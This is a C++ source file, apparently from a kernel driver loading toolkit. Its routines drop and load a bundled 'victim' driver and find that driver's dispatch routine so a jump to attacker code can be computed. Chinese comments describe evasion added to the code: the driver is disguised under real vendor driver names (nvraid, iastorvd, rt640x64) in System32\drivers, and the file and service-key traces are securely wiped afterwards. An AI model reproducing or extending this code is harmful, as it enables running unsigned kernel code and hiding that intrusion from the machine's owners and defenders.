/*******************************************************************************
*
*  (C) COPYRIGHT AUTHORS, 2018 - 2026
*
*  TITLE:       VICTIM.CPP
*
*  VERSION:     1.51
*
*  DATE:        08 Nov 2026
*
*  Victim support routines.
*
* THIS CODE AND INFORMATION IS PROVIDED "AS IS" WITHOUT WARRANTY OF
* ANY KIND, EITHER EXPRESSED OR IMPLIED, INCLUDING BUT NOT LIMITED
* TO THE IMPLIED WARRANTIES OF MERCHANTABILITY AND/OR FITNESS FOR A
* PARTICULAR PURPOSE.
*
*******************************************************************************/

#include "global.h"

/*
* VpCreate
*
* Purpose:
*
* Load victim and obtain handle to it.
*
*/
BOOL VpCreate(
    _Inout_ PKDU_VICTIM_PROVIDER Context,
    _In_opt_ HINSTANCE ModuleBase,
    _Out_opt_ PHANDLE VictimHandle,
    _In_opt_ pfnLoadDriverCallback Callback,
    _In_opt_ PVOID CallbackParam
)
{
    supPrintfEvent(kduEventInformation,
        "[+] Processing victim \"%ws\" driver\r\n",
        Context->Desc);

    return Context->Callbacks.Create(
        ModuleBase,
        Context->Name,
        Context->ResourceId,
        Context->DesiredAccess,
        VictimHandle,
        &Context->Data.VictimImage,
        Callback,
        CallbackParam);
}

/*
* VpRelease
*
* Purpose:
*
* Unload victim and close it handle.
*
*/
BOOL VpRelease(
    _Inout_ PKDU_VICTIM_PROVIDER Context,
    _Inout_opt_ PHANDLE VictimHandle
)
{
    HANDLE victimHandle;

    if (VictimHandle) {
        victimHandle = *VictimHandle;
        if (victimHandle) {
            NtClose(victimHandle);
            *VictimHandle = NULL;
        }
    }

    if (Context->Data.VictimImage) {
        VirtualFree(Context->Data.VictimImage, 0, MEM_RELEASE);
        Context->Data.VictimImage = NULL;
    }

    return Context->Callbacks.Release(Context->Name);
}

/*
* VpExecutePayload
*
* Purpose:
*
* Execute payload inside victim.
*
*/
VOID VpExecutePayload(
    _In_ PKDU_VICTIM_PROVIDER Context,
    _Out_opt_ PHANDLE VictimHandle
)
{
    Context->Callbacks.Execute(Context->Name,
        Context->DesiredAccess,
        VictimHandle);
}

/*
* VppLoadUnloadDriver
*
* Purpose:
*
* Load/Unload driver using Native API.
* This routine will try to force unload driver on loading if Force parameter set to TRUE.
*
*/
NTSTATUS VppLoadUnloadDriver(
    _In_ LPCWSTR Name,
    _In_ LPCWSTR ImagePath,
    _In_ BOOLEAN Force,
    _In_ BOOLEAN Unload,
    _In_opt_ pfnLoadDriverCallback Callback,
    _In_opt_ PVOID CallbackParam
    )
{
    NTSTATUS ntStatus;

    if (Unload) {
        ntStatus = supUnloadDriver(Name, TRUE);
    }
    else {
        ntStatus = supLoadDriverEx(Name, ImagePath, Force, Callback, CallbackParam);
    }

    return ntStatus;
}

/*
* VppBuildDriverName
*
* Purpose:
*
* Create filepath for given victim name.
*
*/
LPWSTR VppBuildDriverName(
    _In_ LPCWSTR VictimName
)
{
    LPWSTR lpFileName;
    SIZE_T cchLength = MAX_PATH * 2;
    SIZE_T cbLength = cchLength * sizeof(WCHAR);

    lpFileName = (LPWSTR)supHeapAlloc(cbLength);
    if (lpFileName == NULL) {
        SetLastError(ERROR_NOT_ENOUGH_MEMORY);
    }
    else {

        if (FAILED(StringCchPrintf(lpFileName,
            cchLength,
            L"%ws\\system32\\drivers\\%ws.sys",
            USER_SHARED_DATA->NtSystemRoot,
            VictimName)))
        {
            supHeapFree(lpFileName);
            lpFileName = NULL;
            SetLastError(ERROR_BUFFER_OVERFLOW);
        }

    }

    return lpFileName;
}

static WCHAR g_VictimServiceName[64] = { 0 };
static WCHAR g_VictimFilePath[MAX_PATH * 2] = { 0 };
static WCHAR g_VictimDirectory[MAX_PATH * 2] = { 0 };
// 实际落盘用的文件名（含 .sys）。VpQueryInformation 按它到已加载模块表里查布局，
// 不能再假设文件名等于设备名。
static WCHAR g_VictimBaseName[64] = { 0 };

/*
* 伪装文件名池
*
* 用正常机器上常见的厂商存储/网络驱动名，配合 System32\drivers 目录，模块表
* 里的 FullPathName 就与一套正常驱动完全一致。候选名必须同时满足：
*   1) System32\drivers\<name>.sys 不存在（绝不覆盖系统文件）；
*   2) Services\<name> 不存在（避免顶掉真实服务键）。
* 两个条件任一不满足就换下一个。
*/
static LPCWSTR g_VictimDisguiseNames[] = {
    L"nvraid",
    L"nvstor",
    L"nvstor64",
    L"amdsata",
    L"amdxata",
    L"iastoravc",
    L"iastorvd",
    L"megasr",
    L"lsi_sas3i",
    L"bxvbda",
    L"bxvbdx",
    L"e1d68x64",
    L"rt640x64",
};

static BOOL VppServiceExists(
    _In_ LPCWSTR ServiceName
)
{
    WCHAR szKey[MAX_PATH];
    UNICODE_STRING usKey;
    OBJECT_ATTRIBUTES oa;
    HANDLE hKey = NULL;
    NTSTATUS ntStatus;

    if (FAILED(StringCchPrintfW(szKey,
        RTL_NUMBER_OF(szKey),
        L"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\%ws",
        ServiceName)))
    {
        // 拼不出来就按「已存在」处理，跳过这个候选，避免误删真实服务键。
        return TRUE;
    }

    RtlInitUnicodeString(&usKey, szKey);
    InitializeObjectAttributes(&oa, &usKey, OBJ_CASE_INSENSITIVE, NULL, NULL);

    ntStatus = NtOpenKey(&hKey, KEY_QUERY_VALUE, &oa);
    if (NT_SUCCESS(ntStatus)) {
        NtClose(hKey);
        return TRUE;
    }

    // 只有明确的「不存在」才算空闲；其它失败（拒绝访问等）一律保守跳过。
    return (ntStatus != STATUS_OBJECT_NAME_NOT_FOUND &&
        ntStatus != STATUS_OBJECT_PATH_NOT_FOUND);
}

/*
* VppBuildVictimPath
*
* Purpose:
*
* Build a random %TEMP% subdirectory with the canonical victim file name.
*
* The file name cannot be randomized: the loaded module list reports the file
* name, and the victim layout lookup (VpQueryInformation) resolves it by name.
* A random directory keeps the path per-run unique without breaking that.
*
*/
static BOOL VppBuildVictimPath(
    _In_ LPCWSTR VictimName,
    _Out_writes_(cchBuffer) LPWSTR Buffer,
    _In_ SIZE_T cchBuffer
)
{
    WCHAR szDrivers[MAX_PATH * 2];
    WCHAR szName[80];
    WCHAR szCandidate[MAX_PATH * 2];
    UCHAR randomBytes[4] = { 0 };
    ULONG i, start = 0;

    if (Buffer == NULL || cchBuffer == 0)
        return FALSE;

    Buffer[0] = 0;

    if (!supGenRandom(randomBytes, sizeof(randomBytes)))
        RtlZeroMemory(randomBytes, sizeof(randomBytes));

    start = randomBytes[0] % RTL_NUMBER_OF(g_VictimDisguiseNames);

    if (SUCCEEDED(StringCchPrintfW(szDrivers,
        RTL_NUMBER_OF(szDrivers),
        L"%ws\\system32\\drivers\\",
        USER_SHARED_DATA->NtSystemRoot)))
    {
        //
        // 首选 System32\drivers：模块表里的路径与一套正常驱动完全一致，
        // 不再出现「%TEMP% 下的随机 .sys」这种一眼假的组合。
        //
        for (i = 0; i < RTL_NUMBER_OF(g_VictimDisguiseNames); ++i) {

            LPCWSTR baseName =
                g_VictimDisguiseNames[(start + i) % RTL_NUMBER_OF(g_VictimDisguiseNames)];

            if (FAILED(StringCchPrintfW(szName,
                RTL_NUMBER_OF(szName),
                L"%ws.sys",
                baseName)))
            {
                continue;
            }

            if (FAILED(StringCchPrintfW(szCandidate,
                RTL_NUMBER_OF(szCandidate),
                L"%ws%ws",
                szDrivers,
                szName)))
            {
                continue;
            }

            // 绝不覆盖已经存在的系统驱动文件。
            if (GetFileAttributesW(szCandidate) != INVALID_FILE_ATTRIBUTES)
                continue;

            // 也不顶掉同名服务键。
            if (VppServiceExists(baseName))
                continue;

            if (FAILED(StringCchCopyW(Buffer, cchBuffer, szCandidate)))
                continue;

            StringCchCopyW(g_VictimBaseName,
                RTL_NUMBER_OF(g_VictimBaseName),
                szName);

            // 服务名与文件名一致：加载后 Services 里看到的就是这套驱动自己的服务。
            StringCchCopyW(g_VictimServiceName,
                RTL_NUMBER_OF(g_VictimServiceName),
                baseName);

            g_VictimDirectory[0] = 0;
            return TRUE;
        }
    }

    //
    // 兜底：%TEMP% 随机目录。文件名仍是正常驱动名 + 随机后缀，保证不撞名。
    //
    if (FAILED(StringCchPrintfW(szName,
        RTL_NUMBER_OF(szName),
        L"%ws%02X%02X.sys",
        g_VictimDisguiseNames[start],
        randomBytes[2],
        randomBytes[3])))
    {
        if (FAILED(StringCchPrintfW(szName,
            RTL_NUMBER_OF(szName),
            L"%ws.sys",
            VictimName)))
        {
            return FALSE;
        }
    }

    {
        WCHAR szDir[MAX_PATH * 2];

        if (!supBuildRandomTempFile(L"", szDir, RTL_NUMBER_OF(szDir)))
            return FALSE;

        SetLastError(ERROR_SUCCESS);
        if (!CreateDirectoryW(szDir, NULL) && GetLastError() != ERROR_ALREADY_EXISTS)
            return FALSE;

        if (FAILED(StringCchPrintfW(Buffer,
            cchBuffer,
            L"%ws\\%ws",
            szDir,
            szName)))
        {
            RemoveDirectoryW(szDir);
            Buffer[0] = 0;
            return FALSE;
        }

        StringCchCopyW(g_VictimDirectory, RTL_NUMBER_OF(g_VictimDirectory), szDir);
    }

    StringCchCopyW(g_VictimBaseName, RTL_NUMBER_OF(g_VictimBaseName), szName);
    return TRUE;
}

/*
* VpCreateCallback
*
* Purpose:
*
* Drop, load and reference victim driver.
*
*/
BOOL VpCreateCallback(
    _In_ HINSTANCE ModuleBase,
    _In_ LPCWSTR Name, //same as device name
    _In_ ULONG ResourceId,
    _In_ ACCESS_MASK DesiredAccess,
    _Out_opt_ PHANDLE VictimHandle,
    _Out_opt_ PVOID* VictimImage,
    _In_opt_ pfnLoadDriverCallback Callback,
    _In_opt_ PVOID CallbackParam
)
{
    BOOL bResult = FALSE;
    NTSTATUS ntStatus;
    PBYTE  drvBuffer = NULL;
    ULONG  resourceSize = 0;
    LPWSTR driverFileName = NULL;
    LPWSTR driverFixedPath = NULL;
    HANDLE deviceHandle = NULL;

    if (VictimHandle)
        *VictimHandle = NULL;
    if (VictimImage)
        *VictimImage = NULL;

    //
    // 落盘路径与文件名的选择见 VppBuildVictimPath：优先 System32\drivers 下的
    // 伪装名，失败再退回 %TEMP% 随机目录。这里只保证路径可用。
    //
    if (g_VictimFilePath[0] == 0)
        VppBuildVictimPath(Name, g_VictimFilePath, RTL_NUMBER_OF(g_VictimFilePath));

    if (g_VictimServiceName[0] == 0)
        supRandomHexName(L"v", g_VictimServiceName, RTL_NUMBER_OF(g_VictimServiceName));

    driverFileName = g_VictimFilePath;
    driverFixedPath = VppBuildDriverName(Name);

    if (driverFileName[0] == 0 || driverFixedPath == NULL) {
        SetLastError(ERROR_PATH_NOT_FOUND);
        if (driverFixedPath)
            supHeapFree(driverFixedPath);
        return FALSE;
    }

    if (driverFileName[0] && driverFixedPath) {

        do {

            if (supIsObjectExists((LPWSTR)L"\\Device", Name)) {

                supPrintfEvent(kduEventError,
                    "[!] Victim driver already loaded, force reload\r\n");

                supPrintfEvent(kduEventError,
                    "[!] Attempt to unload %ws\r\n", Name);

                // 已存在的实例通常来自真实 Process Explorer（服务名 = 设备名）；
                // 先按规范名卸载，找不到再试本次的伪装服务名。
                ntStatus = VppLoadUnloadDriver(
                    Name,
                    driverFixedPath,
                    FALSE,
                    TRUE,
                    NULL,
                    NULL);

                if (!NT_SUCCESS(ntStatus) &&
                    g_VictimServiceName[0] != 0 &&
                    _strcmpi(g_VictimServiceName, Name) != 0)
                {
                    ntStatus = VppLoadUnloadDriver(
                        g_VictimServiceName,
                        driverFixedPath,
                        FALSE,
                        TRUE,
                        NULL,
                        NULL);
                }

                if (!NT_SUCCESS(ntStatus)) 
                {
                    supShowHardError("[!] Could not force unload victim, abort", ntStatus);
                    break;
                }
                else {
                    supPrintfEvent(kduEventInformation,
                        "[+] Previous instance of victim driver unloaded\r\n");
                }
            }

            drvBuffer = (PBYTE)KDULoadResource(ResourceId,
                ModuleBase,
                &resourceSize,
                PROVIDER_RES_KEY,
                TRUE);

            if (drvBuffer == NULL) {
                SetLastError(ERROR_FILE_NOT_FOUND);
                break;
            }

            if (VictimImage) {

                DWORD vSize = 0;
                PVOID vpImage = PELoaderLoadImage(drvBuffer, &vSize);

                if (vpImage == NULL) {

                    supPrintfEvent(kduEventError,
                        "[!] Could not map victim image, abort\r\n");

                    SetLastError(ERROR_INTERNAL_ERROR);
                    break;
                }

                printf_s("[+] Mapped victim image at %p with size 0x%lX bytes\r\n", vpImage, vSize);

                *VictimImage = vpImage;
            }

            ULONG writeBytes;

            printf_s("[+] Extracting victim driver \"%ws\" as \"%ws\"\r\n", Name, driverFileName);

            writeBytes = (ULONG)supWriteBufferToFile(driverFileName,
                drvBuffer,
                resourceSize,
                TRUE,
                FALSE,
                &ntStatus);

            supHeapFree(drvBuffer);

            if (resourceSize != writeBytes) {

                //
                // Driver is in use.
                //
                if (ntStatus == STATUS_SHARING_VIOLATION) {
                    supPrintfEvent(kduEventError,
                        "[!] Sharing violation, driver maybe in use, please close all application(s) that are using this driver\r\n");
                }
                else {

                    supShowHardError("[!] Could not extract victim driver, abort", ntStatus);

                }

                SetLastError(RtlNtStatusToDosError(ntStatus));
                break;
            }

            //
            // Load with the randomized service name first. Some victim drivers
            // resolve their device/registry by their original service name, so
            // treat a failed device open the same as a failed load and retry
            // with the canonical name.
            //
            ntStatus = VppLoadUnloadDriver(
                (g_VictimServiceName[0] != 0) ? g_VictimServiceName : Name,
                driverFileName,
                TRUE,
                FALSE,
                Callback,
                CallbackParam);

            //
            // The queue never asks for a handle here, so verify the load by the
            // device object instead: a driver that failed its DriverEntry can
            // still report a successful NtLoadDriver on some builds.
            //
            if (NT_SUCCESS(ntStatus) && !supIsObjectExists((LPWSTR)L"\\Device", Name)) {

                supPrintfEvent(kduEventError,
                    "[!] Victim loaded but its device is missing\r\n");

                ntStatus = STATUS_UNSUCCESSFUL;
            }

            if (NT_SUCCESS(ntStatus) && VictimHandle) {
                deviceHandle = NULL;
                ntStatus = supOpenDriver(Name, DesiredAccess, &deviceHandle);
            }

            if (!NT_SUCCESS(ntStatus) &&
                g_VictimServiceName[0] != 0 &&
                _strcmpi(g_VictimServiceName, Name) != 0)
            {
                //
                // Drop the randomized instance before retrying.
                //
                VppLoadUnloadDriver(g_VictimServiceName,
                    driverFileName,
                    FALSE,
                    TRUE,
                    NULL,
                    NULL);

                StringCchCopyW(g_VictimServiceName,
                    RTL_NUMBER_OF(g_VictimServiceName),
                    Name);

                ntStatus = VppLoadUnloadDriver(Name,
                    driverFileName,
                    TRUE,
                    FALSE,
                    Callback,
                    CallbackParam);

                if (NT_SUCCESS(ntStatus) && VictimHandle) {
                    deviceHandle = NULL;
                    ntStatus = supOpenDriver(Name, DesiredAccess, &deviceHandle);
                }
            }

            if (NT_SUCCESS(ntStatus)) {

                SetLastError(ERROR_SUCCESS);

                if (VictimHandle)
                    *VictimHandle = deviceHandle;

                bResult = TRUE;

            }
            else {

                if (deviceHandle) {
                    NtClose(deviceHandle);
                    deviceHandle = NULL;
                }

                SetLastError(RtlNtStatusToDosError(ntStatus));
            }

        } while (FALSE);

        supHeapFree(driverFixedPath);
    }

    return bResult;
}

/*
* VppRemoveServiceKey
*
* Purpose:
*
* Remove the service key for the given name. supUnloadDriver only drops it when
* the unload succeeds; a stale key is exactly the kind of record we cannot leave.
*
*/
static VOID VppRemoveServiceKey(
    _In_ LPCWSTR ServiceName
)
{
    WCHAR szKey[MAX_PATH + 64];

    if (ServiceName == NULL || ServiceName[0] == 0)
        return;

    if (SUCCEEDED(StringCchPrintfW(szKey,
        RTL_NUMBER_OF(szKey),
        L"System\\CurrentControlSet\\Services\\%ws",
        ServiceName)))
    {
        supRegDeleteKeyTree(HKEY_LOCAL_MACHINE, szKey);
    }
}

/*
* VpReleaseCallback
*
* Purpose:
*
* Unload victim driver.
*
*/
BOOL VpReleaseCallback(
    _In_ LPCWSTR Name
)
{
    BOOL bResult = FALSE;

    if (g_VictimServiceName[0] != 0 && g_VictimFilePath[0] != 0) {

        bResult = NT_SUCCESS(VppLoadUnloadDriver(g_VictimServiceName,
            g_VictimFilePath,
            FALSE,
            TRUE,
            NULL,
            NULL));

        VppRemoveServiceKey(g_VictimServiceName);

        supSecurelyDeleteFile(g_VictimFilePath);

        if (g_VictimDirectory[0] != 0)
            RemoveDirectoryW(g_VictimDirectory);

        RtlSecureZeroMemory(g_VictimServiceName, sizeof(g_VictimServiceName));
        RtlSecureZeroMemory(g_VictimFilePath, sizeof(g_VictimFilePath));
        RtlSecureZeroMemory(g_VictimDirectory, sizeof(g_VictimDirectory));
        RtlSecureZeroMemory(g_VictimBaseName, sizeof(g_VictimBaseName));

    }
    else {

        LPWSTR driverFileName = VppBuildDriverName(Name);
        if (driverFileName) {
            bResult = NT_SUCCESS(VppLoadUnloadDriver(Name, driverFileName, FALSE, TRUE, NULL, NULL));
            VppRemoveServiceKey(Name);
            supSecurelyDeleteFile(driverFileName);
            supHeapFree(driverFileName);
        }

    }

    return bResult;
}

/*
* VpExecuteCallback
*
* Purpose:
*
* Execute victim payload.
*
*/
VOID VpExecuteCallback(
    _In_ LPCWSTR Name,
    _In_ ACCESS_MASK DesiredAccess,
    _Out_ PHANDLE VictimHandle
)
{
    supOpenDriver(Name, DesiredAccess, VictimHandle);
}

/*
* VpExecuteCallbackEx
*
* Purpose:
*
* Execute victim payload by IOCTL call.
*
*/
VOID VpExecuteCallbackEx(
    _In_ LPCWSTR Name,
    _In_ ACCESS_MASK DesiredAccess,
    _Out_ PHANDLE VictimHandle
)
{
    HANDLE victimHandle = NULL;
    ULONG dummy = 0;

    if (NT_SUCCESS(supOpenDriver(Name, DesiredAccess, &victimHandle))) {

        supCallDriver(victimHandle, 0xBADDAB, &dummy, sizeof(dummy), &dummy, sizeof(dummy));

    }

    *VictimHandle = victimHandle;
}

/*
* VppOpenExistingDriverDevice
*
* Purpose:
*
* Open existing victim by it device name.
*
*/
BOOL VppOpenExistingDriverDevice(
    _In_ LPCWSTR Name,
    _In_ ACCESS_MASK DesiredAccess,
    _Out_opt_ PHANDLE VictimHandle
)
{
    HANDLE deviceHandle = NULL;
    NTSTATUS ntStatus;
    LPWSTR lpDeviceName;
    SIZE_T sz;

    if (VictimHandle)
        *VictimHandle = NULL;

    sz = 64 + (1 + _strlen(Name)) * sizeof(WCHAR);
    lpDeviceName = (LPWSTR)supHeapAlloc(sz);
    if (lpDeviceName) {

        StringCchPrintf(lpDeviceName,
            sz / sizeof(WCHAR),
            L"\\Device\\%ws",
            Name);

        ntStatus = supOpenDriverEx(lpDeviceName, DesiredAccess, &deviceHandle);
        if (NT_SUCCESS(ntStatus)) {
            if (VictimHandle)
                *VictimHandle = deviceHandle;
        }
        else {
            SetLastError(RtlNtStatusToDosError(ntStatus));
        }

        supHeapFree(lpDeviceName);
    }

    return (deviceHandle != NULL);
}

/*
* VpExecuteFromExistingCallback
*
* Purpose:
*
* Execute victim payload in existing loaded driver.
*
*/
VOID VpExecuteFromExistingCallback(
    _In_ LPCWSTR Name,
    _In_ ACCESS_MASK DesiredAccess,
    _Out_ PHANDLE VictimHandle
)
{
    VppOpenExistingDriverDevice(Name, DesiredAccess, VictimHandle);
}

/*
* VpCreateFromExistingCallback
*
* Purpose:
*
* Create victim from existing loaded driver.
*
*/
BOOL VpCreateFromExistingCallback(
    _In_ HINSTANCE ModuleBase,
    _In_ LPCWSTR Name,
    _In_ ULONG ResourceId,
    _In_ ACCESS_MASK DesiredAccess,
    _Out_opt_ PHANDLE VictimHandle,
    _Out_opt_ PVOID* VictimImage,
    _In_opt_ pfnLoadDriverCallback Callback,
    _In_opt_ PVOID CallbackParam)
{
    UNREFERENCED_PARAMETER(Callback);
    UNREFERENCED_PARAMETER(CallbackParam);

    if (VictimHandle) *VictimHandle = NULL;

    if (VictimImage) {

        *VictimImage = NULL;

        DWORD resourceSize = 0;
        PBYTE drvBuffer = (PBYTE)KDULoadResource(ResourceId,
            ModuleBase,
            &resourceSize,
            PROVIDER_RES_KEY,
            TRUE);

        if (drvBuffer == NULL) {
            SetLastError(ERROR_FILE_NOT_FOUND);
            return FALSE;
        }

        DWORD vSize = 0;
        PVOID vpImage = PELoaderLoadImage(drvBuffer, &vSize);

        supHeapFree(drvBuffer);

        if (vpImage == NULL) {

            supPrintfEvent(kduEventError,
                "[!] Could not map victim image, abort\r\n");

            SetLastError(ERROR_INTERNAL_ERROR);
            return FALSE;
        }

        printf_s("[+] Mapped victim image at %p with size 0x%lX bytes\r\n", vpImage, vSize);

        *VictimImage = vpImage;

    }

    return VppOpenExistingDriverDevice(Name, DesiredAccess, VictimHandle);
}

/*
* VpReleaseCallbackStub
*
* Purpose:
*
* Stub routine.
*
*/
BOOL VpReleaseCallbackStub(
    _In_ LPCWSTR Name
)
{
    UNREFERENCED_PARAMETER(Name);

    return TRUE;
}

/*
* VpLoadDriverCallback
*
* Purpose:
*
* supLoadDriverEx callback to store specific data in registry entry.
*
*/
NTSTATUS CALLBACK VpLoadDriverCallback(
    _In_ PUNICODE_STRING RegistryPath,
    _In_opt_ PVOID Param
)
{
    ULONG victimId;
    NTSTATUS ntStatus = STATUS_SUCCESS;
    VICTIM_LOAD_PARAMETERS* params;

    UNREFERENCED_PARAMETER(RegistryPath);
   
    if (Param == NULL)
        return STATUS_INVALID_PARAMETER_2;
    
    params = (VICTIM_LOAD_PARAMETERS*)Param;

    victimId = params->Provider->VictimId;
    if (victimId >= KDU_VICTIM_MAX)
        victimId = KDU_VICTIM_DEFAULT;

    switch (victimId) {
    case KDU_VICTIM_PE1627:
    case KDU_VICTIM_PE1702:
    default:
        // None.
        break;
    }

    return ntStatus;
}

/*
* VpQueryInformation
*
* Purpose:
*
* Query various victim information.
*
*/
_Success_(return != FALSE)
BOOL VpQueryInformation(
    _In_ PKDU_VICTIM_PROVIDER Context,
    _In_ VICTIM_INFORMATION VictimInformationClass,
    _Inout_ PVOID Information,
    _In_ ULONG InformationLength)
{
    BOOL bResult = TRUE;
    PVICTIM_IMAGE_INFORMATION imageInfo;
    PVICTIM_DRIVER_INFORMATION driverInfo;

    PVOID dispatchSignature = 0;
    ULONG signatureSize = 0;

    PVOID sectionBase;
    ULONG sectionSize;

    switch (VictimInformationClass) {

    case VictimImageInformation:

        if (InformationLength == sizeof(VICTIM_IMAGE_INFORMATION)) {

            imageInfo = (VICTIM_IMAGE_INFORMATION*)Information;

            dispatchSignature = Context->Data.DispatchSignature;
            signatureSize = Context->Data.DispatchSignatureLength;

            if (dispatchSignature == NULL || signatureSize == 0) {
                RtlSecureZeroMemory(imageInfo, sizeof(*imageInfo));
                break;
            }

            sectionBase = ntsupLookupImageSectionByName((CHAR*)TEXT_SECTION,
                TEXT_SECTION_LENGTH,
                (PVOID)Context->Data.VictimImage,
                &sectionSize);

            if (sectionBase && sectionSize) {

                PBYTE ptrCode = NULL;

                ptrCode = (PBYTE)ntsupFindPattern((PBYTE)sectionBase,
                    sectionSize,
                    (PBYTE)dispatchSignature,
                    signatureSize);

                if (ptrCode) {
                    ULONG_PTR imageBase = (ULONG_PTR)Context->Data.VictimImage;
                    imageInfo->DispatchOffset = (ULONG)((ULONG_PTR)ptrCode - imageBase);
                    imageInfo->DispatchPageOffset = imageInfo->DispatchOffset & 0xfff;

                    ULONG_PTR pageHead = (ULONG_PTR)ptrCode & ~(ULONG_PTR)0xfff;
                    imageInfo->JumpValue = (ULONG)((LONG_PTR)pageHead - (LONG_PTR)ptrCode - 5);

                    printf_s("[+] Victim dispatch: rva 0x%lX (image base 0x%p, section 0x%p), jump 0x%lX\r\n",
                        imageInfo->DispatchOffset, (PVOID)imageBase, sectionBase, imageInfo->JumpValue);
                }
                else {
                    SetLastError(ERROR_NOT_FOUND);
                    bResult = FALSE;
                }
            }
            else {
                SetLastError(ERROR_SECTION_NOT_FOUND);
                bResult = FALSE;
            }
        }
        else {
            SetLastError(ERROR_INVALID_PARAMETER);
            bResult = FALSE;
        }
        break;

    case VictimDriverInformation:

        if (InformationLength == sizeof(VICTIM_DRIVER_INFORMATION)) {

            driverInfo = (VICTIM_DRIVER_INFORMATION*)Information;

            PRTL_PROCESS_MODULE_INFORMATION target;
            PRTL_PROCESS_MODULES modulesList = (PRTL_PROCESS_MODULES)supGetLoadedModulesList(FALSE, NULL);
            if (modulesList) {

                ANSI_STRING driverNameAs;
                UNICODE_STRING driverNameUs;

                WCHAR szTargetDriver[MAX_PATH];

                // 文件名已经随机化（伪装成正常驱动），不能再按设备名拼 *.sys。
                if (g_VictimBaseName[0] != 0)
                    StringCchCopyW(szTargetDriver, MAX_PATH, g_VictimBaseName);
                else
                    StringCchPrintf(szTargetDriver, MAX_PATH, L"%ws.sys", Context->Name);
                RtlInitUnicodeString(&driverNameUs, szTargetDriver);

                driverNameAs.Buffer = NULL;
                driverNameAs.Length = driverNameAs.MaximumLength = 0;

                NTSTATUS ntStatus;

                ntStatus = RtlUnicodeStringToAnsiString(&driverNameAs, &driverNameUs, TRUE);
                if (NT_SUCCESS(ntStatus) && driverNameAs.Buffer) {

                    target = (PRTL_PROCESS_MODULE_INFORMATION)ntsupFindModuleEntryByName(modulesList, driverNameAs.Buffer);
                    if (target) {
                        driverInfo->LoadedImageBase = (ULONG_PTR)target->ImageBase;
                        driverInfo->ImageSize = target->ImageSize;
                    }

                    RtlFreeAnsiString(&driverNameAs);
                }
                else {
                    SetLastError(RtlNtStatusToDosError(ntStatus));
                    bResult = FALSE;
                }
                supHeapFree(modulesList);
            }
            else {
                SetLastError(ERROR_INTERNAL_ERROR);
                bResult = FALSE;
            }
        }
        else {
            SetLastError(ERROR_INVALID_PARAMETER);
            bResult = FALSE;
        }

        break;

    case VictimRopChainInformation:
        UNREFERENCED_PARAMETER(Information);
        bResult = FALSE;
        break;

    default:
        UNREFERENCED_PARAMETER(Information);
        bResult = FALSE;
        break;
    }

    return bResult;
}
